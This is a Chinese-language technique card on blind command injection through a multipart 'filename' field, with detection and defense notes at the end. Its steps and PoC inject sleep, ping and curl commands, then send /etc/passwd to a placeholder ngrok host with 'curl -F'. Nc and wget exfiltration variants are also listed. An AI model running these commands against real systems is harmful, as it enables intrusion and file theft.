---
id: web-generic-command-injection-filename-blind-sleep-ping-ngrok-curl-f-exfil
title: multipart filename 字段盲命令注入：sleep 延迟确认 → ping -c + tcpdump 看 ICMP → curl 回连 ngrok 抓请求 → curl -F shl=@/etc/passwd 上传外带文件
type: scenario
domain: web
path: web/generic
technique: filename-blind-cmd-injection-sleep-icmp-ngrok-curl-f-exfil
tags:
- web
- command-injection
- blind
- oob
- icmp
- ngrok
- curl
- file-exfil
- multipart
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1361
  verified_at: '2026-12-17T13:25:19+08:00'
  notes: 已对照原文与图 01-08 核对：multipart 字段 filename 注入、sleep 5→6.113、sleep 10→11.137、ping -c 5 + tcpdump -i venet0 -n icmp 5 对 echo request/reply、curl 回连 ngrok 在 127.0.0.1:4040 看到 GET /（User-Agent curl/7.19.7 与 X-Forwarded-For）、curl -F shl=@/etc/passwd 的 POST（name=shl filename=passwd、Content-Length 2425、body 为 passwd 内容）均与图一致；字段 nudeimages/crop_path/crop_image 与图 01/03 一致；正文已把原 ngrok 子域名替换为占位。未验证点：未复现该接口。原文无受影响版本声明，未设 versions；无竞赛或题目名与来源信息。
url: /docs/web/generic/web-generic-command-injection-filename-blind-sleep-ping-ngrok-curl-f-exfil/
draft: false
kb_aliases:
- multipart filename 命令注入
- 盲命令注入 sleep 验证
- ping -c + tcpdump ICMP 验证
- ngrok 接收命令注入回连
- curl -F @/etc/passwd 外带
- curl -F shl=@file
---

## 一句话结论

图片裁剪/上传的 multipart 表单里，`filename` 字段（表单字段值而非文件）被拼进服务端 shell 命令，且响应不回显：先 `sleep 5`/`sleep 10` 看响应延迟（6.113s / 11.137s）确认注入，再 `ping -c 5 <攻击者IP>` 配 `tcpdump -i <iface> -n icmp` 收到 5 个 ICMP echo 请求确认带外可达，随后 `curl <ngrok 域名>` 在 ngrok 本地 Web 控制台（127.0.0.1:4040）看到目标发来的 GET 请求，最后 `curl -F shl=@/etc/passwd <ngrok 域名>` 把服务器本地文件以 multipart 表单 POST 到 ngrok 收到，完成盲命令注入的文件外带。

## 原理

- **注入点**：上传/裁剪请求的 multipart 字段 `filename`（同表单还有 `nudeimages`、`crop_path`（临时文件 `/home/www/html/.../tempImageUpload/xxxx.jpg`）、`crop_image` 等）被后端用于 shell 命令（如裁剪/转换时的文件名拼接）。字段值原样进入命令字符串，`sleep`、`ping`、`curl` 等任意命令前后用分隔符拼接即可执行——原文只给出行为侧证据（延迟/ICMP/回连），未给出后端源码。
- **无回显 → 时间盲注**：`sleep 5` 命中的请求比正常慢 5-6 秒（原文记 6.113s）、`sleep 10` 慢 10-11 秒（11.137s）；改动数字延迟随之变化，即可确认命令被执行且响应被延迟（Burp 响应时间即可读）。
- **无回显 → ICMP 带外**：`ping -c 5 <attacker IP>` 让目标机向攻击者发 5 个 ICMP echo request；攻击者在服务器上 `tcpdump -i <interface> -n icmp` 抓到 5 对 echo request/reply（源为受害站 IP），证明目标机可出站且命令真的执行。
- **无回显 → HTTP 带外（ngrok）**：攻击者本地 `./ngrok http 80` 拿到公网域名（ngrok 子域名），注入 `curl <该域名>` 让靶机发 HTTP GET；ngrok 的本地 Web 界面 `http://127.0.0.1:4040` 记录请求的 Raw 内容（`GET / HTTP/1.1`、`User-Agent: curl/7.19.7 (x86_64-redhat-linux-gnu) libcurl/7.19.7 NSS/3.27.1 zlib/1.2.3 ...`、`X-Forwarded-For: <受害站 IP>`），既能确认命令执行，又能看到目标机 User-Agent/来源 IP。
- **文件外带**：curl 的 `-F name=@file` 会读取本地文件并作为 multipart/form-data 的一个字段上传：`curl -F shl=@/etc/passwd blablabla.ngrok.io` → ngrok 收到 POST，`Content-Disposition: form-data; name="shl"; filename="passwd"`、`Content-Type: application/octet-stream`，body 即 `/etc/passwd` 内容（`root:x:0:0:...`），从而无需回显即可读任意可读文件。
- **为什么选 ngrok**：目标要能出站访问公网；ngrok 免公网服务器、自带 HTTPS 与请求检查器（127.0.0.1:4040），适合快速验证 HTTP 回连与临时接收外带数据。

## 触发条件

- Web 应用的 multipart 表单某字段（本例 `filename`）被直接/间接拼进服务端 shell 命令，字段值允许 shell 元字符与空格。
- 响应不回显命令输出（盲或半盲），需要带外验证。
- 目标机为 Linux 且有 `sleep`、`ping`、`curl`（或 wget/nc 等替代）；目标可出站访问攻击者服务器（ICMP/HTTP）。
- 攻击者有收到回连的途径：可直接用公网服务器 + tcpdump，或 ngrok 这类隧道 + 本地请求检查器。

## 利用步骤

1. 抓包找到上传/裁剪接口的 multipart 请求，逐个字段（`filename` 等）尝试注入。
2. 时间盲注确认：字段填 `sleep 5`，看响应是否延迟约 5 秒；再改 `sleep 10` 看延迟是否随之变化。
3. ICMP 带外确认：`ping -c 5 <attacker IP>`，攻击者侧 `tcpdump -i <iface> -n icmp` 观察 5 个 echo request。
4. HTTP 带外确认：攻击者 `./ngrok http 80`，注入 `curl <ngrok 域名>`，在 `http://127.0.0.1:4040` 看请求 Raw（curl User-Agent、X-Forwarded-For）。
5. 文件外带：注入 `curl -F shl=@/etc/passwd <ngrok 域名>`，在 ngrok 的 POST 请求里读取 multipart 字段的 `/etc/passwd` 内容；换 `@<路径>` 读其他可读文件（配置、私钥、源码等）。
6. 若需回显命令输出而非文件：`curl -F x=@/tmp/out <url>`（先重定向命令输出到临时文件）或改用其它带外通道。

## PoC

```text
# 在 multipart 的 filename 字段中依次提交（原文实测）
sleep 5                                  # 响应延迟 6.113s
sleep 10                                 # 响应延迟 11.137s
ping -c 5 <attacker-IP>                  # 攻击者：tcpdump -i <iface> -n icmp → 5 个 echo request
curl <subdomain>.ngrok.io                # 攻击者：./ngrok http 80；http://127.0.0.1:4040 看到 GET /
curl -F shl=@/etc/passwd <subdomain>.ngrok.io   # ngrok 收到 POST：name="shl" filename="passwd"，body 为 /etc/passwd
```

```http
POST / HTTP/1.1
User-Agent: curl/7.19.7 (x86_64-redhat-linux-gnu) libcurl/7.19.7 NSS/3.27.1 zlib/1.2.3 libidn/1.18 libssh2/1.4.2
Host: <subdomain>.ngrok.io
Content-Length: 2425
Expect: 100-continue
Content-Type: multipart/form-data; boundary=...
X-Forwarded-For: <victim-site-IP>

Content-Disposition: form-data; name="shl"; filename="passwd"
Content-Type: application/octet-stream
root:x:0:0:root:/root:/bin/bash
...
```

## 变体与关联

- **其它带外通道**（同族盲注外带卡）：netcat 推文件 [[web-generic-command-injection-blind-exfil-netcat]]、wget 请求头/POST 外带 [[web-generic-command-injection-blind-exfil-wget]]、ping -p 填充负载外带 [[web-generic-command-injection-blind-exfil-icmp-ping-p]]、SMB/Telnet 外带 [[web-generic-command-injection-blind-exfil-smb-net-use-copy]]、[[web-generic-command-injection-blind-exfil-telnet]]。
- **curl 选项注入**（URL 被拼进 curl 命令时用 `-F` 外带）见 [[web-generic-command-injection-curl-url-option-injection-f-upload-file]]；本例是命令注入后主动用 `curl -F` 上传文件，触发面不同。
- **上传文件名注入**：文件名落盘后被下游 `os.system` 使用见 [[web-generic-command-injection-upload-filename-os-system]]；本例是表单字段 `filename` 的值直接进命令。
- **变体**：`sleep` 可用 `ping -c 1 127.0.0.1`/`timeout` 等替代做时间盲注；HTTP 回连可换 dnslog/远程 VPS；`curl -F` 也可换成 `curl --data-binary @file`、`wget --post-file`、`nc attacker port < file`。
- **边界**：无回显时必须依赖出站可达（内网目标可能无法回连公网，需要用可被目标访问的内网地址）；`curl -F` 要求目标有 curl；ngrok 公网域名若被目标出站策略拦截则换自有域名。

## 检测与防御

- **检测**：WAF/日志对 multipart 字段值中的 `sleep`/`ping`/`curl`/`;`/`|`/`$()`/反引号 等做告警；主机侧对 Web 进程子进程（WEB→sh -c 含 sleep/ping/curl）做监控；出站 ICMP/HTTP 到陌生域名的异常；ngrok 域名特征。
- **防御**：参数化调用（避免 shell 拼接，用数组/库 API）；对进入命令的文件名做白名单（只允许 `[A-Za-z0-9._-]`）；禁用 Web 进程出站与 ICMP；禁用不必要的 curl/ping 等组件；服务器最小权限。
- **响应**：按日志回溯注入字段与命令，排查是否已外带文件；轮换可能泄露的凭据、检查持久化。
